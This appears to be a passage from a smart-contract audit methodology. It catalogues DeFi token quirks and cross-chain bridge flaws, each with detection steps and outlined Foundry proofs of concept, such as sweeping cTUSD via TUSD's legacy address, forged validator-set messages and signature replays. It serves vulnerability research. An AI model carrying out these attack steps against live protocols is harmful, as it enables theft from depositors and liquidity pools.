  1. For permit griefing: find all `token.permit(owner, spender, value, deadline, v, r, s)` calls in the protocol. Does the protocol call `permit` AND the subsequent `transferFrom` in the SAME transaction? If separate transactions — grief risk. Check: what happens if `permit` reverts? Does the outer function revert entirely, leaving a position unresolvable?
  2. For DAI-vs-2612: find "universal permit" or "try-permit" patterns. Check: does the adapter call `permit(holder, spender, nonce, expiry, allowed, v, r, s)` (DAI) or `permit(owner, spender, value, deadline, v, r, s)` (EIP-2612) based on token type? If not — pass a DAI permit for a 2612 token or vice versa and observe the argument confusion.
  3. For cross-chain approve: find bridge/executor message handlers that process `approve()` messages. Is there any guarantee the `transferFrom` is delivered in the same block? If not, what is the window?
- **RUN-IT (PoC):** (a) Foundry fork; sign a valid EIP-2612 permit for the victim; front-run it via `vm.prank(attacker); token.permit(victim, protocol, value, deadline, v, r, s)` before the victim's `permitAndDeposit` call; assert the victim's `permitAndDeposit` reverts with "ERC20Permit: invalid signature" (nonce already consumed) while the victim's funds are not deposited. (b) Deploy DAI-interface token; call universal-permit adapter with DAI-style signature on a 2612 token; assert the resulting `allowance(owner, spender)` is 1 (interpreted from `bool true`) not MAX. (c) Fork a bridge scenario with a 1-block delivery delay; in the delivery window, `transferFrom(victim, attacker, amount)` using the approval message; assert attacker holds victim's tokens.

---

### E14.9 — Token with arbitrary transfer callbacks to third parties (CryptoPunks-wrapper / KYC tokens)

- **Finds:** Token calls an arbitrary external contract (`transferHook`, KYC oracle, royalty receiver) during `transfer()`; that third-party contract can be manipulated to revert (DoS) or manipulated by the attacker (reentrancy into the calling protocol)
- **Where / trigger:** Wrapped CryptoPunks, royalty-enforcing tokens (Manifold-based), KYC-gated tokens where `transfer()` pings a registry. Also: tokens with mint/burn callbacks to staking contracts. Any DeFi protocol that accepts these as collateral or distributes them as rewards.
- **Edge angle:** This is rarer and almost entirely unresearched in audit reports. The callback destination is determined by the TOKEN's state (e.g. the royalty address), not the protocol's state — so a protocol audit that doesn't inspect the token's implementation will miss it entirely.
- **Detection steps:**
  1. Inspect the token contract's `_beforeTokenTransfer` / `_afterTokenTransfer` / `transfer` override for external calls.
  2. Map what the external call target can do: can it revert? Can it call back?
  3. If it can revert: does the protocol have a recovery path for stuck collateral?
  4. If it can call back: apply full reentrancy check to the protocol function.
- **RUN-IT (PoC):** Deploy a mock token with `_afterTokenTransfer` that calls `attacker.callback()`; register it as collateral; in `callback()`, re-enter `lending.borrow(MAX)` or trigger griefing revert.

---

### E14.10 — Double / multiple entry-point token: `sweepToken` drains protocol via secondary address (Compound sweepToken)

- **Finds:** Protocol contract has a `sweepToken(address token)` / `rescueTokens(address token)` / `recoverERC20(address token)` function that anyone (or an admin) can call to recover accidentally-sent tokens, with an exclusion check for the protocol's primary managed token (`require(token != underlying)`). A double-entry-point token exposes TWO contract addresses that share the same underlying balance (e.g. TUSD has a proxy at address A and a legacy/implementation address at address B — both respond to ERC-20 calls and modify the same balance). The exclusion check covers address A but not address B → calling `sweepToken(B)` drains the protocol's TUSD balance recorded under address A.
- **Where / trigger:** Compound V2 cToken contracts and any forked cToken implementations with a `sweepToken` admin function. Any vault or lending market that (a) uses an upgradeable proxy token as its managed asset, (b) has a rescue-token function, and (c) excludes only the proxy address from rescue. Affected tokens: TUSD (primary: `0x0000000000085d4780B73119b644AE5ecd22b376`, legacy: `0x8dd5fbce2f6a956c3022ba3663759011dd51e73e` — same balance), FRAX variants, any protocol token with a migration-phase dual address.
- **Edge angle:** The exclusion check `require(token != underlying)` is an address-equality check, not a balance-identity check. Two token addresses can be fundamentally the same asset (same underlying balance) while being different addresses. Auditors check the rescue function for "does it exclude the managed asset?" and stop after verifying the primary address is excluded — they don't enumerate secondary addresses for the same balance. The Compound `sweepToken(TUSD_legacy)` vector was disclosed but the generalization (any dual-address token + rescue function = same attack) is under-hunted.
- **Detection steps:**
  1. Find `sweepToken(address token)` / `recoverERC20` / `rescueTokens` in the protocol.
  2. Read the exclusion logic: `require(token != asset())` or `require(token != underlying)`. Is this checking ONE address?
  3. For every token in scope: check whether it is an upgradeable proxy. `cast storage <tokenAddress> 0x360894a13ba1a3210667c828492db98dca3e2076e9515471c64cc7d01ea08908` — if non-zero, there is an implementation address. Is the implementation address ALSO a valid ERC-20 entry point?
  4. For TUSD specifically: call `IERC20(0x8dd5fbce...).balanceOf(cTUSD)` — it should equal `IERC20(0x0000000...).balanceOf(cTUSD)` (same balance, different address).
  5. Call `sweepToken(secondaryAddress)` in simulation; assert whether the protocol's primary balance is affected.
- **RUN-IT (PoC):** Foundry fork (Compound V2, TUSD cToken active block); call `cTUSD.sweepToken(0x8dd5fbce2f6a956c3022ba3663759011dd51e73e)` (TUSD legacy address); assert `IERC20(TUSD_PRIMARY).balanceOf(cTUSD)` drops by the swept amount while cToken accounting records no change; assert depositors' `exchangeRateCurrent()` falls (undercollateralization). Victim = cTUSD depositors. Not self-harm.

---

### E14.11 — Reverts-on-zero-value-transfer: reward loop DoS bricking distribution

- **Finds:** Protocol's reward distribution loop calls `token.transfer(user, pendingAmount)` where `pendingAmount` can be zero (user with no accrued rewards, or a dust amount rounding to zero). Certain tokens (LEND, some NFT-related tokens, custom token implementations with strict validation) revert on zero-value transfers → the entire `distributeRewards()` / `batchClaim()` / `sweep()` call reverts. If the loop is over ALL users (not just the caller), the entire distribution is permanently bricked for every user in that batch until the zero-amount user's record is manually handled.
- **Where / trigger:** Staking or yield contracts with batch-distribution functions: `distributeRewards(address[] users)`, `massUpdatePools()`, `batchHarvest()`. Any loop pattern: `for (uint i; i < users.length; i++) { token.transfer(users[i], pending[users[i]]); }` where `pending` can be zero. Also: sweep/recovery functions that iterate over all token holders. Affected token examples: LEND (Aave v1 governance token), USDC on some testnets, custom tokens with `require(amount > 0, "zero transfer")`.
- **Edge angle:** The DoS is triggered by a legitimate state (a user who joined after the last distribution, or a user with a dust balance that rounds to zero under integer division). The attack requires no exploit mechanics — just a well-timed deposit from an attacker who ensures their pending rewards are zero when the batch runs. The permanent DoS aspect is the severity: once the loop is stuck on the zero-amount user, no subsequent rewards can be distributed to anyone in that batch, and the contract may not have an admin bypass.
- **Detection steps:**
  1. Find batch-transfer loops in reward/distribution functions: `for(...) { token.transfer(users[i], amounts[i]); }`.
  2. Check: can `amounts[i]` be zero? Trace how `amounts[i]` is computed — does integer division ever produce 0 before the transfer?
  3. Check: does the token revert on `transfer(address, 0)`? Deploy or check the token's source for `require(amount > 0)` or equivalent in `_transfer`.
  4. Check: is there a `if (amount == 0) continue;` guard before each transfer? If absent — vulnerable.
  5. Check the d-xyz/weird-erc20 "reverts-on-zero-value-transfer" list: https://github.com/d-xyz/weird-erc20?tab=readme-ov-file#revert-on-zero-value-transfers
- **RUN-IT (PoC):** Deploy mock token with `require(amount > 0, "zero transfer")` in `_transfer`; add it as reward token; create two stakers: staker A with earned rewards, staker B with zero earned rewards; call `distributeRewards([A, B])` — assert the entire call reverts because of B, leaving A unable to claim their legitimate rewards. Not self-harm (B can trigger this accidentally without malicious intent).

---

### E14.12 — Upgradeable token code: post-integration semantic change (USDC / TUSD proxy upgrade)

- **Finds:** Protocol integrates with an upgradeable proxy token (USDC, TUSD, FRAX, any ERC-1967 proxy). At integration time, the token's behavior is tested and confirmed. The token's admin subsequently upgrades the implementation, changing transfer semantics: adds a fee-on-transfer (E14.1 becomes exploitable), adds a blacklist (E14.4 becomes exploitable), changes `decimals()` (E14.6 becomes exploitable), or adds transfer hooks. The protocol's code — which hard-coded assumptions made at the original integration time — is now broken or exploitable without any change to the protocol's own contracts.
- **Where / trigger:** Any protocol that whitelists or integrates a token that is an ERC-1967 upgradeable proxy. Detection: `cast storage <tokenAddress> 0x360894a13ba1a3210667c828492db98dca3e2076e9515471c64cc7d01ea08908` — if non-zero, the token is upgradeable. Most-exposed protocols: lending markets that whitelist collateral tokens without upgrade-watch, vaults that assume a token's `decimals()` is immutable, DEX pools where the fee model is baked into the pool's math at creation.
- **Edge angle:** This is a LATENT finding that becomes active on a governance vote. Static audits at a snapshot will pass every check. The vulnerability is not in the protocol's code — it is in the ABSENCE of a monitoring/upgrade-watch mechanism that would trigger a circuit breaker or pause on token implementation change. Most audit reports note "token is upgradeable" as a risk without quantifying the impact; making the impact CONCRETE (show which specific protocol function breaks and how) is what makes this a valid HIGH rather than an informational.
- **Detection steps:**
  1. For each token in scope: check implementation slot (ERC-1967: `0x360894...`). If non-zero → token is upgradeable.
  2. Identify the upgrade admin (`ProxyAdmin` address, `Ownable` owner). Who can upgrade? What is the governance process?
  3. For each currently-assumed behavior (no fee, fixed decimals, no hooks, no pause), trace the protocol function that would break if that behavior changed. Write a concrete impact statement: "If USDC adds a 0.01% transfer fee, `vault.deposit()` will silently record `amount` but only receive `amount × 0.9999`, causing `totalAssets()` to exceed the actual balance by an accumulating margin."
  4. Check: does the protocol have a mechanism to pause or circuit-break if the token's implementation changes? `cast logs --from-block 0 --to-block latest <tokenAddress> --sig "Upgraded(address)"` — monitor for past upgrades as evidence of upgrade frequency.
- **RUN-IT (PoC):** Foundry fork; deploy a mock ERC-1967 proxy token with a fee-free implementation; run `protocol.deposit(1000e6)` → verify clean accounting; then `vm.store(tokenProxy, 0x360894..., newFeeImplementation)` to simulate a token upgrade to a 1% FOT implementation; run `protocol.deposit(1000e6)` again → assert `protocol.totalAssets()` over-counts by 10e6 (the fee). Victim = existing depositors whose share price is now diluted.

---

### E14.13 — Dynamic / toggleable fee: fee-state at integration ≠ fee-state at runtime

- **Finds:** Protocol integrates with a token that has a fee SWITCH or variable fee RATE (e.g. `setFee(uint256 bps)`, `toggleTax()`, `updateTaxRate(uint256)`). The fee is 0% at the time of audit and integration testing, so E14.1's fee-on-transfer accounting defense is never built. The token owner or DAO subsequently turns the fee on (or increases it from a low-but-nonzero rate) → the E14.1 attack surface materializes retroactively against a protocol that never anticipated it.
- **Where / trigger:** Governance tokens with adjustable tokenomics (common in BSC/DeFi ecosystems where "anti-dump tax" mechanics are popular), tokens with "temporary" fee waivers during protocol launch, tokens where the whitelist-from-fee mechanism excludes some protocols but not all. The attack: once the fee is turned on, any deposit to the protocol under-records received amount; a well-timed withdraw-after-deposit exploits the discrepancy immediately.
- **Edge angle:** E14.1 targets tokens that ALWAYS have a fee. This child targets tokens where the fee is CURRENTLY ZERO at audit time but CAN be turned on. A snapshot audit will ALWAYS PASS — the bug only appears if you ask "can this token's behavior change?" Static analysis and Foundry forks against the current state cannot catch this; it requires reading the token's governance/admin interface. The finding is structural-latent: it exists today, it is just not yet exploitable. Severity depends on the credibility of the fee being turned on (governance vote, owner multisig, past precedent).
- **Detection steps:**
  1. For each whitelisted collateral/reward token: grep or read token source for `setFee`, `toggleFee`, `setTaxRate`, `updateBuyTax`, `updateSellTax`, `setTransferTax` — regardless of current value.
  2. Read the current fee: `token.fee()`, `token.taxRate()`, `token.transferTax()`. If currently 0 but the setter exists → latent.
  3. Check who can call the setter: if `onlyOwner` or a multisig → latent but credible (keys get compromised, owners change). If DAO governance → check governance history for past fee changes.
  4. Check whether the protocol's accounting uses balance-diff (`balAfter - balBefore`) or `amount` directly. If `amount` → the protocol has NO defense against FOT; latent becomes critical the moment the fee turns on.
  5. Check: does the token's whitelist mechanism exclude the protocol from fees? If not explicitly whitelisted → turning on the fee immediately applies to the protocol.
- **RUN-IT (PoC):** Foundry fork; (1) `protocol.deposit(1000e18)` with fee=0 → assert `protocol.totalAssets() == 1000e18` (clean); (2) `vm.prank(tokenOwner); token.setFee(100)` (1% fee); (3) `protocol.deposit(1000e18)` again → assert `protocol.totalAssets() records 1000e18 but token.balanceOf(protocol)` increased by only 990e18 (10e18 discrepancy); (4) attacker withdraws 1000e18 worth of shares → assert net drain on other depositors. Victim = depositors who deposited before the fee was turned on (their shares are now worth less than recorded).

---

## E13 — Bridge / cross-chain message validation & replay

> **Why this cluster is under-hunted:** Bridge bugs require understanding TWO chains simultaneously, plus the off-chain relayer/validator layer. Most wardens don't have this stack. Bridge exploits are also the highest-dollar class ($190M Nomad, $320M Wormhole, $570M BNB) — the payout-to-competition ratio is the best in DeFi. Each child below targets a specific validation failure mode with a distinct detection approach.

> **⚠ FLOOR, not ceiling — RE-SCOPED GENERATIVE AXIS.** The 9 children below cover the 2022-era validator-attested lock-mint archetype with excellent depth — but the modern bridge surface is far broader. Run the GENERATOR for THIS target: for **every place a cross-chain action is AUTHORIZED, ORDERED, SETTLED, REFUNDED, or CONFIGURED** — enumerate all validation steps (signature, Merkle proof, nonce, chain-ID, threshold, timeout, relayer config, solver-fill proof) AND all actor roles (guardian, validator, solver/filler, DVN, executor, sequencer, L2 messenger, ZK proof verifier). The children are exemplar depth-aids for the lock-mint archetype — not a complete surface. The modern bridge surface NOT covered by the 9 validator-bridge children includes: intent/solver bridges (Across/deBridge/UniswapX — solver paid without fill, settlement race), generic-messaging-layer config bugs (LayerZero trusted-remote unset, CCIP DVN misconfiguration, Hyperlane ISM default), L2-native messengers (Optimism xDomainMessageSender spoof, Arbitrum retryable-ticket aliasing), and ZK light-client state-proof bridges (invalid MPT proof, wrong state root — relevant to any sp1-helios light client). A clean child list ≠ a clean method; always hunt the modern architecture classes after clearing the validator-bridge checklist.

---

### E13.1 — Zero-root / default-value trusted Merkle root accepted as valid proof (Nomad pattern)

- **Finds:** Bridge message verification accepts `bytes32(0)` or the default initialization value as a valid Merkle root → ANY message, crafted by anyone, passes proof validation → free minting of bridged tokens
- **Where / trigger:** Cross-chain message bridges that use Merkle trees or commitment schemes for message proof. Look for: `require(acceptedRoots[root], "bad root")` where `acceptedRoots[0x00...] = true` was set during initialization or upgrade. Also: `bytes32 confirmedAt = confirmAt[root]` where the zero root has a `confirmAt` mapping entry due to a default value.
- **Edge angle:** Zero-value initialization of Merkle roots is a footgun that static analysis never catches (it looks like a valid `mapping` read). It required understanding the semantic meaning of a zero-root in the proof verification context. The "crowd looting" characteristic — any user can replay the first valid-looking transaction — means the vulnerability is catastrophic even when discovered by a single person.
- **Detection steps:**
  1. Find the bridge's `process()` / `dispatch()` / `execute()` function — the one that verifies a Merkle proof and releases funds.
  2. Check how the root is validated: `require(confirmAt[messageRoot] != 0 && confirmAt[messageRoot] <= block.timestamp)` — if `confirmAt[bytes32(0)]` was ever set non-zero during initialization, any message with a zero-valued proof passes.
  3. Trace initialization: does the constructor or `initialize()` call any function that writes to `confirmAt` or `acceptedRoots` for `bytes32(0)`?
  4. Check upgrade history: did a routine upgrade `initialize()` set a new `committedRoot` to `0x00`?
- **RUN-IT (PoC):** Foundry fork (Nomad mainnet block 15,259,460):

---

### E13.2 — Merkle proof under-validation: incomplete path check / wrong library (BNB pattern)

- **Finds:** Bridge uses a Merkle proof library that doesn't fully verify the path to the root — e.g. fails to check that intermediate nodes have no right child (IAVL bug) → attacker forges a valid-looking proof for a message they don't own
- **Where / trigger:** Bridges using custom or less-audited Merkle libraries (IAVL, Patricia trie, Sparse Merkle Tree) rather than battle-tested OpenZeppelin `MerkleProof`. Also: bridges where the proof format was ported across ecosystems (Cosmos → EVM) without re-auditing the range proof semantics.
- **Edge angle:** OpenZeppelin's `MerkleProof` is correct; custom SMT/IAVL libraries are not. This requires reading the PROOF LIBRARY source, not just the bridge contract. Very few auditors go deep on non-standard Merkle implementations.
- **Detection steps:**
  1. Find all `verify(proof, root, leaf)` or equivalent calls in the bridge's message execution path.
  2. Identify the library: is it OZ `MerkleProof`? If not — READ the library source.
  3. For IAVL-based bridges (Cosmos-EVM bridges): check whether `verifyRangeProof` enforces that inner nodes have `rightHash == nil`. (BNB bridge did not.)
  4. Test with a proof where an inner node's right-child field is populated — does it still verify?
- **RUN-IT (PoC):** Construct a malformed proof (add extra right-child data to an inner node); call `bridge.verifyProof(forgedProof, validRoot, fakeMintLeaf)`; assert it returns `true` when it should return `false`.

---

### E13.3 — Deprecated signature verification function in guardian/validator set (Wormhole pattern)

- **Finds:** Bridge's signature verification calls a deprecated function that doesn't validate the signer's address matches the expected guardian set → attacker passes fake signer data that the function doesn't authenticate → mints tokens without real guardian approval
- **Where / trigger:** Bridges on non-EVM chains (Solana, NEAR, Cosmos) where the signature validation logic uses system programs or sysvar accounts that must be explicitly validated but aren't. Also: EVM bridges where `ecrecover` is called but the returned address is never checked against the guardian whitelist.
- **Edge angle:** Deprecated functions are often not in the diff for the current audit cycle. They appear in older code paths that were "not changed this release." The Wormhole Solana exploit used `load_instruction_at()` which was deprecated precisely because it doesn't validate the sysvar program account — the patch existed, it just wasn't deployed yet.
- **Detection steps:**
  1. Identify all signature verification function calls in the bridge's `submitVAA` / `processMessage` / `verifySignatures` equivalent.
  2. For each: does it verify BOTH (a) the cryptographic signature AND (b) that the signer is in the current guardian/validator set?
  3. For Solana programs: check for `load_instruction_at()` vs `load_instruction_at_checked()` — the unchecked version doesn't verify the sysvar account.
  4. Check what happens if `ecrecover` returns `address(0)` (for invalid sigs): is `address(0)` in the guardian set?
- **RUN-IT (PoC):** Requires Solana localnet (not Foundry). Deploy test VAA with spoofed sysvar account; call Wormhole's `post_vaa`; assert it accepts without real guardian signatures. For EVM version: call `bridge.verifySignatures` with empty/invalid sig and guardian address = address(0); assert returns true if address(0) is in set.

---

### E13.4 — Missing nonce / double-execute: same message processed twice on destination

- **Finds:** Bridge destination contract processes a cross-chain message but does not record it as "used" (no nonce, no message hash in `processedMessages` mapping) → identical message replayed → double-mint or double-credit
- **Where / trigger:** Any `receiveMessage()` / `execute()` / `mint()` function on a bridge destination. Look for: absence of `require(!processed[messageHash])` followed by `processed[messageHash] = true`. Also: relayers that can re-submit valid messages that weren't "consumed" on-chain.
- **Edge angle:** Nonce tracking is conceptually obvious but implementation gaps are common: (a) nonce is stored but never checked on re-entry, (b) the check is for nonce-per-sender but not nonce-per-message (multicall), (c) the nonce is stored in a different slot than the one being checked.
- **Detection steps:**
  1. Find the `executeMessage` / `processMessage` function on the DESTINATION contract.
  2. Check: is there a `processedMessages[messageHash] = true` set? Is it set BEFORE or AFTER the token mint? (Before = safe; after = TOCTOU window.)
  3. Call the function twice with the same message bytes; assert the second call reverts.
- **RUN-IT (PoC):** Foundry fork; encode a valid bridge message; call `bridge.execute(message)` twice; assert second call does NOT mint tokens (if it does, the nonce check is broken).

---

### E13.5 — Missing chain-ID in message: cross-chain replay to steal bridged funds

- **Finds:** Message format doesn't include a `destinationChainId` or `sourceChainId` field → a message destined for chain A is replayed on chain B (where the same contract address may exist) → double-release of tokens
- **Where / trigger:** Bridges deployed to multiple EVM chains at the same address (via CREATE2 / immutable bytecode). Any message processed on chain A can be relayed to chain B if the bridge on B also validates it as a new valid message. Look for message structs in the ABI that lack `uint256 chainId` or `bytes32 domainSeparator`.
- **Edge angle:** Chain-ID checking is obvious for signatures (EIP-712 domain separator) but often forgotten for the raw cross-chain MESSAGE payload. Particularly dangerous when the bridge is deployed via factory to the same address on all chains.
- **Detection steps:**
  1. Inspect the bridge's message schema (ABI or struct): does it include `sourceChainId` and `destinationChainId`?
  2. Check the validation logic: are both fields verified against `block.chainid` and the expected source?
  3. Deploy the same bridge on a second Foundry fork (different chain ID); replay a message from chain A on chain B.
- **RUN-IT (PoC):** Run two Foundry fork instances (Ethereum + Polygon); capture a valid message processed on Ethereum; replay it on the Polygon fork at the same bridge address; assert it releases tokens.

---

### E13.6 — Validator-set threshold manipulation: unauthorized guardian set update

- **Finds:** Bridge allows updating the guardian/validator set; the `updateGuardianSet` / `setValidators` message is validated by the CURRENT set → attacker finds a path to forge a valid update signed by a compromised minority → installs attacker-controlled validator set → all subsequent messages are attacker-controlled
- **Where / trigger:** Any bridge with an upgradeable validator/guardian set that is updated via cross-chain governance messages validated by the existing set. Look for `setValidators(newSet)` where the update is signed by `threshold` of the old set. If threshold is low (50%+1 of a small committee), the attack is cheap.
- **Edge angle:** Most auditors check that validator set updates require a supermajority. They miss: (a) the update transaction format includes the new set but not the new threshold — old threshold applies to a new, possibly smaller set; (b) off-chain key management is not in scope but a partial key compromise makes this exploitable.
- **Detection steps:**
  1. Find `setValidators` / `updateGuardianSet` in bridge contracts.
  2. Check: what's the signing threshold? Is it dynamic (% of current set) or fixed?
  3. After the update: does the NEW threshold apply to the NEW set, or the OLD threshold?
  4. Check whether the minimum guardian set size is enforced.
- **RUN-IT (PoC):** Foundry fork; forge a `setValidators` VAA signed by `threshold` keys (create test keys); apply it; assert the new guardian set is installed; forge a subsequent `mint(attacker, maxAmount)` VAA signed by the attacker's keys; assert it's accepted.

---

### E13.7 — Premature finality assumption: message accepted before source-chain block is final (reorg exploit)

- **Finds:** Bridge accepts messages after a small block confirmation count (e.g. 12 blocks on PoW, or 1 slot on a pre-merge L2) → a chain reorg on the source chain invalidates the message → but tokens are already minted on destination → attacker can double-spend via reorg
- **Where / trigger:** Bridges from PoW chains (any ETC, DOGE bridges) or L2s before they reach "finalized" status. Look for `confirmations < safeConfirmations` in relayer code. Particularly relevant for Optimistic Rollup bridges that use 7-day fraud proof windows — the risk is inverted: too LONG a window creates UX issues, too SHORT creates reorg risk.
- **Edge angle:** Finality assumptions are off-chain relayer parameters, not on-chain contract logic — standard contract audits miss them entirely. The PoC requires simulating a reorg, which most auditors can't do. However, for Immunefi purposes, demonstrating the LOGIC FLAW (message accepted at N confirmations when chain's safe confirmation is M > N) is sufficient without actually executing a reorg.
- **Detection steps:**
  1. Read the relayer/oracle code: what's the minimum `confirmations` before a message is relayed?
  2. Compare against the source chain's probabilistic finality (ETH: 64 slots for finalized, ETC: ~1000 blocks historically safe).
  3. Check: is `confirmations` a governance parameter that can be reduced? Who controls it?
  4. For L2 → L1 bridges: is the state root proven via fraud proof (7d delay) or ZK proof (near-instant)? ZK is safe; fraud proof + fast withdrawal path creates the reorg window.
- **RUN-IT (PoC):** Hardhat/Foundry fork; mine the source chain to confirmation depth N; call `bridge.submitMessage(message, proof)`; assert message is accepted; then simulate reorg by reverting to the fork state before block N; assert the destination chain still holds the minted tokens (the bridge has no mechanism to un-mint).

---

### E13.8 — EIP-712 domain confusion: missing chainId / verifyingContract allows cross-chain replay

- **Finds:** Permit, meta-transaction, or signed-order validates signature via EIP-712 but domain separator omits `chainId` or `verifyingContract` → signature valid for protocol A on chain X is replayed on protocol B on chain Y (or same protocol on different chain) → unauthorized action executed
- **Where / trigger:** Any function accepting a user signature (permit, order fill, delegation, governance vote) that constructs a `DOMAIN_SEPARATOR` without BOTH `chainId` and `verifyingContract`. Also: protocols deployed at the same address on multiple chains via CREATE2 where the domain separator only differs by `chainId` — if `chainId` is missing, all chains share the same separator.
- **Edge angle:** EIP-712 domain confusion affecting 40+ wallets (Coinspect 2024): wallets didn't alert users when signing for a different chainId. This means a malicious dApp can obtain signatures on a cheap/fake chain and replay them on mainnet. The protocol-side fix is ensuring the domain separator includes both fields AND verifying them in `_hashTypedDataV4`. Many protocols implement EIP-712 manually (not via OZ) and forget one field.
- **Detection steps:**
  1. Find all `DOMAIN_SEPARATOR` / `_domainSeparatorV4()` computations.
  2. Assert it includes: `name`, `version`, `chainId` (set to `block.chainid`, NOT hardcoded), `verifyingContract` (set to `address(this)`).
  3. Check whether `chainId` is stored as an immutable set at deploy time — if so, it's wrong on a fork (or after a future chain split).
  4. Find the signature verification: does it call `ECDSA.recover(domainSeparatedHash, sig)` and check the result against the expected signer?
  5. Test replay: sign on chain ID 5 (Goerli), replay on chain ID 1 (mainnet) using same contract address.
- **RUN-IT (PoC):** Foundry two-chain test: `vm.chainId(5)` → obtain permit signature; `vm.chainId(1)` → call `permit(owner, spender, value, deadline, v, r, s)`; assert it succeeds if chainId is not in the domain separator.

**Source:** https://www.coinspect.com/blog/chainid-eip-712-implementation-issue/ | https://scsfg.io/hackers/signature-attacks/

---

### E13.9 — EIP-1271 isValidSignature replay: sibling smart-account cross-replay (Alchemy/Permit2 2023)

- **Finds:** One EOA owns two smart-contract accounts (A and B); signature created for account A is accepted by account B because `isValidSignature(hash, sig)` validates against the EOA key without including the account address in the signed message → signature from A replays on B → unauthorized token transfers via Permit2 / CoW Protocol
- **Where / trigger:** ERC-1271-compatible smart wallets (LightAccount, OKX SmartAccount, Safe variants) integrated with Permit2 or CoW Protocol order signing. The bug: `isValidSignature` calls `ECDSA.recover(hash, sig)` and checks against `owner()` — but `hash` doesn't include `address(this)`, so two accounts with the same owner have identical valid signatures for the same message hash.
- **Edge angle:** This requires understanding both ERC-1271 internals AND the Permit2 usage pattern. Most auditors audit the smart account OR the consuming protocol in isolation — never the cross-account interaction between two instances. Alchemy discovered and disclosed this in October 2023 (coordinated, no exploit). ERC-7739 was proposed to fix it via defensive rehashing.
- **Detection steps:**
  1. Find `isValidSignature(bytes32 hash, bytes calldata signature)` in the smart account contract.
  2. Check: does `hash` include `address(this)` or any account-specific salt? If no → replay possible across accounts.
  3. Check Permit2 integration: does the protocol use `permit2.permitTransferFrom(permit, transferDetails, owner, signature)` where `owner` is a smart account?
  4. Test: create two instances of the same account contract with the same EOA owner; sign a Permit2 message for account A; replay on account B.
- **RUN-IT (PoC):** Foundry fork (Ethereum mainnet); deploy two LightAccount instances with the same EOA owner; create a Permit2 transfer signed by EOA for account A's token; call `permit2.permitTransferFrom(...)` with account B as `owner`, providing account A's signature; assert it succeeds.

**Source:** https://www.alchemy.com/blog/erc-1271-signature-replay-vulnerability | https://eips.ethereum.org/EIPS/eip-7739

---

### E13.10 — Intent/solver bridge: solver paid without valid fill, repayment-race, and parameter-mismatch (Across/deBridge/UniswapX)

- **Finds:** In intent/solver architectures (Across V2/V3, deBridge DLN, UniswapX cross-chain), a solver (relayer/filler) is reimbursed by the source-chain settlement contract for having filled an order on the destination chain. Three payable sub-patterns: (a) **Paid-without-fill**: the settlement contract validates the fill claim's signature/proof but does not verify that the `outputToken`, `outputAmount`, or `recipient` in the fill exactly matches the depositor's order parameters — solver claims reimbursement for a fill that delivered the wrong token, less amount, or wrong recipient. (b) **Refund-and-repay race**: a deposit with `fillDeadline` can be refunded on the source chain if the deadline passes; and the solver can claim relay repayment once they fill on destination; if both can occur in the same block (deadline expires just as the fill lands), the depositor gets a refund AND the solver gets a repayment → double-spend of the locked funds. (c) **Across V3 repayment-chain manipulation**: the depositor specifies `repaymentChain` in their deposit — the solver is repaid on that chain. An attacker who IS the depositor can specify a repayment chain where the solver (a trusted third party) cannot easily receive funds, griefing solver economics; or a solver can claim repayment on a chain with higher gas reimbursement than the actual cost.
- **Where / trigger:** Across Protocol V2/V3 `SpokePool.deposit` + `SpokePool.fillRelay` + `HubPool.executeRootBundle`. deBridge `DlnSource.createOrder` + `DlnDestination.fulfillOrder` + claim. UniswapX `Reactor.execute` + `UniversalRouter`. The key invariant: **solver is reimbursed IFF the fill exactly matched the order**. Find where the reimbursement claim is verified and check whether `outputToken`, `outputAmount`, and `recipient` are all validated.
- **Edge angle:** Classic bridges move LOCKED FUNDS — the invariant is "locked == released." Intent bridges move SOLVER CAPITAL — the invariant is "fill happened AND fill matched AND fill was used (not replayed)." The attack surface is the proof-of-fill mechanism: cross-chain message attestations are often validated by a set of signers or an oracle, not a Merkle proof, so the validation is weaker. Most bridge security research focuses on the lock-mint archetype; intent bridges have almost no published attack literature despite $10B+ TVL.
- **Detection steps:**
  1. Map the full claim/settlement flow: deposit on source → fill on destination → claim reimbursement on source (or hub). Identify EVERY parameter in the deposit that must be reflected in the fill: token, amount, recipient, fillDeadline, outputToken, outputAmount.
  2. At the reimbursement claim step: check each parameter. Is `outputToken == depositedOutputToken`? Is `outputAmount >= depositedOutputAmount` (or exactly equal)? Is `recipient == depositedRecipient`?
  3. Check the timing: can `refund(depositId)` and `claimRepayment(depositId)` both succeed if called in the same block when `fillDeadline == block.timestamp`?
  4. For Across specifically: read `SpokePool.fillRelay` — does it validate `repaymentChainId` against an allowed list, or can any chain be specified by the filler?
- **RUN-IT (PoC):** Foundry fork on Ethereum mainnet; set up an Across V3 deposit for 1000 USDC → destination fill of 900 USDC (under-fill); call `SpokePool.fillRelay` with the under-fill parameters; then call `HubPool.executeRootBundle` claiming full 1000 USDC reimbursement; assert solver receives 1000 USDC from the hub while only delivering 900 USDC to the recipient. Victim = Across LP pool (100 USDC drained per fill).

---

### E13.11 — Generic messaging layer config: LayerZero trusted-remote unset / DVN misconfiguration / CCIP lane default

- **Finds:** Protocol using LayerZero V1/V2, CCIP, or Hyperlane has (a) no `trustedRemote` / `peers` set for a chain it intends to support → any caller on the remote chain can trigger the local `lzReceive` handler; or (b) DVN/executor left at the default configuration → messages are validated only by LayerZero's centralized default DVN, creating a single-point-of-failure on LayerZero infrastructure; or (c) the `lzReceive` handler doesn't check `msg.sender == endpoint` OR `_srcAddress == trustedRemote[_srcChainId]` → direct call bypass.
- **Where / trigger:** Any OApp (LayerZero V2 `IOAppReceiver._lzReceive`) or V1 consumer (`ILayerZeroReceiver.lzReceive`). CCIP: `CCIPReceiver._ccipReceive` where `msg.sender != ccipRouter` is not validated. Hyperlane: `IMessageRecipient.handle` where `msg.sender != mailbox` is not validated. Two distinct attack paths: (1) missing peer → a message from chain X with `srcAddress = attacker` is accepted because `peers[eid] == bytes32(0)` (unset = accept all); (2) missing msg.sender check → call `lzReceive` directly without going through the endpoint.
- **Edge angle:** The "trusted remote not set" bug was well-known in LayerZero V1 docs but developers still forget it for new chains added post-launch. In V2, `peers(eid)` returning `bytes32(0)` is silently treated as "unset" — some implementations accept the message anyway (depending on whether the OApp extends `OApp.sol`'s `_lzReceive` with the peer check or not). The DVN misconfiguration angle is newer: if the OApp never called `setConfig`, it inherits the endpoint's default ULN config, which may use a DVN the application developer doesn't control or hasn't reviewed. This is a systemic risk that is NEVER caught by audits that only read the OApp contract itself.
- **Detection steps:**
  1. Find all `lzReceive` / `_lzReceive` / `ccipReceive` / `handle` implementations.
